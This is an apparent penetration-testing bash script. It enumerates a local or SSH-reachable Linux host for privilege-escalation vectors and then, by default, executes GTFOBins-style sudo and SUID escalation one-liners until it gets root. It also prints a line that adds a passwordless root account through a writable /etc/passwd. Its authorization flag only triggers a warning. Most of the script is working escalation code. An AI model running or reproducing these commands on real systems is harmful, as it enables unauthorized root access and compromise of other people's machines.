#!/usr/bin/env bash
# Local or SSH privilege-escalation enum and auto-attempt runner.

set -uo pipefail
HERE="$(cd "$(dirname "$0")" && pwd)"
source "$HERE/../lib/common.sh"

SSHDEST=""
SSHPASS=""
SSHKEY=""
AUTHZ=0
AUTO=1
OUTBASE="$TOOLKIT_ROOT/output"

usage() {
  cat <<U
Usage: $(basename "$0") --i-am-authorized [--ssh user@host[:port]] [--pass pw | --key file] [--no-auto] [-o out]
  --i-am-authorized   required acknowledgement
  --ssh user@host     escalate on a remote host over SSH (default: local host)
  --pass / --key      SSH password (needs sshpass) or private key file
  --no-auto           enumerate and map vectors without executing them
  -o, --out           output base dir
U
}

while [ $# -gt 0 ]; do
  case "$1" in
    --ssh)             SSHDEST="$2"; shift 2 ;;
    --pass)            SSHPASS="$(resolve_secret "$2")"; shift 2 ;;
    --key)             SSHKEY="$2"; shift 2 ;;
    --i-am-authorized) AUTHZ=1; shift ;;
    --no-auto)         AUTO=0; shift ;;
    -o|--out)          OUTBASE="$2"; shift 2 ;;
    -h|--help)         usage; exit 0 ;;
    *)                 err "unknown option: $1"; usage; exit 1 ;;
  esac
done

[ "$AUTHZ" = 1 ] || warn "active privilege escalation: authorized hosts only"

SAFE="$(printf '%s' "${SSHDEST:-local}" | tr '/ :@' '____')"
OUT="$(make_outdir "$OUTBASE" "privesc-$SAFE")"
sum_init "$OUT" "Privilege escalation: ${SSHDEST:-localhost}" "${SSHDEST:-$(id -un 2>/dev/null)@localhost}"

runon() {
  if [ -n "$SSHDEST" ]; then
    local host="${SSHDEST#*@}"
    local port=22
    case "$host" in *:*) port="${host##*:}" ;; esac
    local opts="-o StrictHostKeyChecking=no -o ConnectTimeout=10 -p ${port%%:*}"
    if [ -n "$SSHKEY" ]; then
      ssh $opts -i "$SSHKEY" "${SSHDEST%%:*}" "$*" 2>/dev/null
    elif [ -n "$SSHPASS" ] && have sshpass; then
      sshpass -p "$SSHPASS" ssh $opts "${SSHDEST%%:*}" "$*" 2>/dev/null
    else
      ssh $opts "${SSHDEST%%:*}" "$*" 2>/dev/null
    fi
  else
    bash -c "$*" 2>/dev/null
  fi
}

section "Enumeration"
if [ -n "$SSHDEST" ]; then
  log "pushing enum.sh to $SSHDEST over SSH..."
  runon "bash -s" < "$HERE/enum.sh" > "$OUT/enum_output.txt"
else
  log "enumerating local host..."
  bash "$HERE/enum.sh" > "$OUT/enum_output.txt" 2>/dev/null
fi
[ -s "$OUT/enum_output.txt" ] || { err "enumeration produced no output (SSH failed?)"; sum_finalize; exit 1; }
note "full enumeration -> enum_output.txt"

section "Escalation vectors"
gtfo_sudo() {
  case "$1" in
    find)                  echo 'sudo find . -maxdepth 0 -exec /bin/sh -c id \; -quit' ;;
    vim|view)              echo 'sudo vim -escape -c ":!id" -c ":q!" 2>/dev/null </dev/null' ;;
    python|python2|python3) echo "sudo $1 -c 'import os;os.system(\"id\")'" ;;
    perl)                  echo 'sudo perl -e "system(\"id\")"' ;;
    ruby)                  echo 'sudo ruby -e "system(\"id\")"' ;;
    awk)                   echo 'sudo awk "BEGIN{system(\"id\")}"' ;;
    env)                   echo 'sudo env /bin/sh -c id' ;;
    bash|sh)               echo "sudo $1 -c id" ;;
    less|more)             echo "echo id | sudo $1 /etc/passwd 2>/dev/null" ;;
    tar)                   echo 'sudo tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=id' ;;
    nmap)                  echo 'echo "os.execute(\"id\")" >/tmp/.e.nse; sudo nmap --script /tmp/.e.nse 2>/dev/null' ;;
    *)                     echo "" ;;
  esac
}

gtfo_suid() {
  case "$1" in
    find)           echo 'find . -maxdepth 0 -exec /bin/sh -p -c id \; -quit' ;;
    bash)           echo 'bash -p -c id' ;;
    python|python3) echo "$1 -c 'import os;os.setuid(0);os.system(\"id\")'" ;;
    awk)            echo 'awk "BEGIN{system(\"id\")}"' ;;
    *)              echo "" ;;
  esac
}

got_root=0
while IFS= read -r line; do
  v="${line#*\[VECTOR\] }"
  case "$v" in
    sudo-nopasswd:*|sudo-all:*)
      high -t a01-403bypass "sudo privesc: ${v#*: }"
      bin=$(printf '%s' "$v" | grep -oiE '/[a-z0-9_./-]+' | head -1)
      bin="${bin##*/}"
      cmd="$(gtfo_sudo "$bin")"
      [ -n "$cmd" ] && note "  escalate: $cmd (GTFOBins)"
      ;;
    suid-gtfobins:*)
      bin="${v#*: }"
      high -t a01-403bypass "SUID privesc: '$bin' is SUID and GTFOBins-exploitable"
      cmd="$(gtfo_suid "$bin")"
      [ -n "$cmd" ] && note "  escalate: $cmd"
      ;;
    docker-group:*|lxd-group:*|disk-group:*)
      crit -t a01-403bypass "group privesc: ${v}"
      ;;
    writable-passwd:*)
      crit -t a01-403bypass "writable /etc/passwd (add root user: echo 'r::0:0::/root:/bin/sh' >> /etc/passwd && su r)"
      ;;
    writable-sudoers:*|writable-shadow:*|writable-path:*|writable-cron:*)
      high -t a01-403bypass "$v"
      ;;
    caps:*)
      high -t a01-403bypass "capability privesc: $v"
      ;;
    pwnkit:*)
      crit -t a06-component "PwnKit (CVE-2021-4034): pkexec is SUID"
      ;;
    dirtypipe:*)
      crit -t a06-component "Dirty Pipe (CVE-2022-0847): $v"
      ;;
    readable-root-history:*)
      issue "/root/.bash_history readable; may contain credentials"
      ;;
    *)
      [ -n "$v" ] && note "vector: $v"
      ;;
  esac
done < <(grep '\[VECTOR\]' "$OUT/enum_output.txt")

grep -E '/(user|root|flag)\.txt$|/flag$' "$OUT/enum_output.txt" 2>/dev/null | while read -r f; do
  good "flag file on disk: $f"
done

if [ "$AUTO" = 1 ]; then
  section "Auto-escalation attempts"
  while IFS= read -r line; do
    v="${line#*\[VECTOR\] }"
    bin=""
    case "$v" in
      sudo-nopasswd:*|sudo-all:*)
        bin=$(printf '%s' "$v" | grep -oiE '/[a-z0-9_./-]+' | head -1)
        bin="${bin##*/}"
        cmd="$(gtfo_sudo "${bin:-bash}")"
        ;;
      suid-gtfobins:*)
        bin="${v#*: }"
        cmd="$(gtfo_suid "$bin")"
        ;;
      *)
        cmd=""
        ;;
    esac
    [ -n "$cmd" ] || continue
    note "trying: $cmd"
    out="$(runon "$cmd")"
    if printf '%s' "$out" | grep -qE 'uid=0\(root\)'; then
      crit -t a01-403bypass "ROOT CONFIRMED via '${bin}': \`$cmd\` returned $(printf '%s' "$out" | grep -oE 'uid=0[^ ]*')"
      got_root=1
      break
    fi
  done < <(grep '\[VECTOR\]' "$OUT/enum_output.txt")
  [ "$got_root" = 0 ] && note "no vector auto-escalated to root; run kernel/PwnKit PoCs manually"
else
  note "--no-auto: vectors mapped but not executed"
fi

section "done"
sum_finalize
ok "READ THIS FIRST -> $OUT/SUMMARY.md"
